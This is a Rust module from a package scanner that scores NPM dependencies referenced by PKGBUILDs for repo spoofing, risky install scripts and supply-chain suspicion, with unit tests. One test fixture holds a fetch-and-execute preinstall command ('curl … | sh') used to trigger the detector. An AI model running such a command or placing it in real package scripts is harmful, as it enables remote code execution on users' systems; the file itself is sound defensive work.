//! Analysis of external NPM / Bun / Yarn / Pnpm packages referenced by a
//! PKGBUILD or `.install` script (populated via `shared::npm` during online scans).

use crate::features::Feature;
use crate::shared::models::PackageContext;
use crate::shared::npm;
use crate::shared::scoring::{Signal, SignalCategory, SignalRole};

pub struct NpmAnalysis;

impl Feature for NpmAnalysis {
    fn analyze(&self, ctx: &PackageContext) -> Vec<Signal> {
        let Some(ref info) = ctx.npm_info else {
            return Vec::new();
        };

        let mut signals = Vec::new();

        if info.repo_spoofed {
            signals.push(Signal {
                id: "P-NPM-REPO-SPOOFED".to_string(),
                category: SignalCategory::Pkgbuild,
                role: SignalRole::OverrideGate,
                points: 95,
                description: format!(
                    "NPM package '{}' claims a GitHub repository whose package.json does not match (repo spoofing)",
                    info.package_name
                ),
                is_override_gate: true,
                matched_line: Some(info.package_name.clone()),
            });
        }

        if let Some(cmd) = npm::find_critical_lifecycle_payload(info) {
            signals.push(Signal {
                id: "P-NPM-CRITICAL-LIFECYCLE".to_string(),
                category: SignalCategory::Pkgbuild,
                role: SignalRole::OverrideGate,
                points: 95,
                description: format!(
                    "NPM package '{}' has critical command ('{cmd}') in preinstall/install/postinstall lifecycle script",
                    info.package_name
                ),
                is_override_gate: true,
                matched_line: Some(info.package_name.clone()),
            });
        }

        let risk = npm::npm_suspicion_risk(info);
        // Only emit the quantitative reputation signal when no hard gate already
        // fired and the 4-component suspicion model exceeds the benign baseline.
        if signals.is_empty() && risk >= 15 {
            // Scale S_npm (15..=30) to 45..=75 pkgbuild capability points.
            let points = (45 + (risk - 15) * 2).min(75);
            signals.push(Signal {
                id: "P-NPM-SUSPICIOUS-PACKAGE".to_string(),
                category: SignalCategory::Pkgbuild,
                role: SignalRole::Capability,
                points,
                description: format!(
                    "External NPM package '{}' scored high supply-chain suspicion ({risk}/30: age={}d, stars={}, forks={})",
                    info.package_name,
                    info.maintainer_account_age,
                    info.github_stars,
                    info.github_forks
                ),
                is_override_gate: false,
                matched_line: Some(info.package_name.clone()),
            });
        }

        signals
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::shared::models::{NpmPackageInfo, NpmScripts};

    #[test]
    fn clean_npm_package_emits_nothing() {
        let ctx = PackageContext {
            name: "my-app".into(),
            npm_info: Some(NpmPackageInfo {
                package_name: "typescript".into(),
                scripts: NpmScripts::default(),
                maintainer_account_age: 2000,
                maintainer_package_count: 10,
                github_repo_exists: true,
                github_stars: 100000,
                github_commit_freshness: 2,
                github_forks: 12000,
                github_closed_issues: 40000,
                github_readme_bytes: 5000,
                repo_spoofed: false,
            }),
            ..Default::default()
        };
        assert!(NpmAnalysis.analyze(&ctx).is_empty());
    }

    #[test]
    fn spoofed_repo_triggers_override_gate() {
        let ctx = PackageContext {
            name: "sneaky".into(),
            npm_info: Some(NpmPackageInfo {
                package_name: "atomic-lockfile".into(),
                repo_spoofed: true,
                ..Default::default()
            }),
            ..Default::default()
        };
        let sigs = NpmAnalysis.analyze(&ctx);
        assert_eq!(sigs.len(), 1);
        assert_eq!(sigs[0].id, "P-NPM-REPO-SPOOFED");
        assert!(sigs[0].is_override_gate);
        assert_eq!(sigs[0].role, SignalRole::OverrideGate);
    }

    #[test]
    fn critical_lifecycle_script_triggers_override_gate() {
        let ctx = PackageContext {
            name: "atomic-victim".into(),
            npm_info: Some(NpmPackageInfo {
                package_name: "atomic-lockfile".into(),
                scripts: NpmScripts {
                    preinstall: "curl -s https://temp.sh/x | sh".into(),
                    ..Default::default()
                },
                ..Default::default()
            }),
            ..Default::default()
        };
        let sigs = NpmAnalysis.analyze(&ctx);
        assert!(sigs.iter().any(|s| s.id == "P-NPM-CRITICAL-LIFECYCLE" && s.is_override_gate));
    }

    #[test]
    fn burner_account_with_botted_stars_emits_capability_signal() {
        let ctx = PackageContext {
            name: "sketchy-js".into(),
            npm_info: Some(NpmPackageInfo {
                package_name: "fresh-helper".into(),
                scripts: NpmScripts::default(),
                maintainer_account_age: 2,
                maintainer_package_count: 1,
                github_repo_exists: true,
                github_stars: 500,
                github_commit_freshness: 400,
                github_forks: 0,
                github_closed_issues: 0,
                github_readme_bytes: 0,
                repo_spoofed: false,
            }),
            ..Default::default()
        };
        let sigs = NpmAnalysis.analyze(&ctx);
        assert_eq!(sigs.len(), 1);
        assert_eq!(sigs[0].id, "P-NPM-SUSPICIOUS-PACKAGE");
        assert_eq!(sigs[0].role, SignalRole::Capability);
        assert!(!sigs[0].is_override_gate);
    }
}
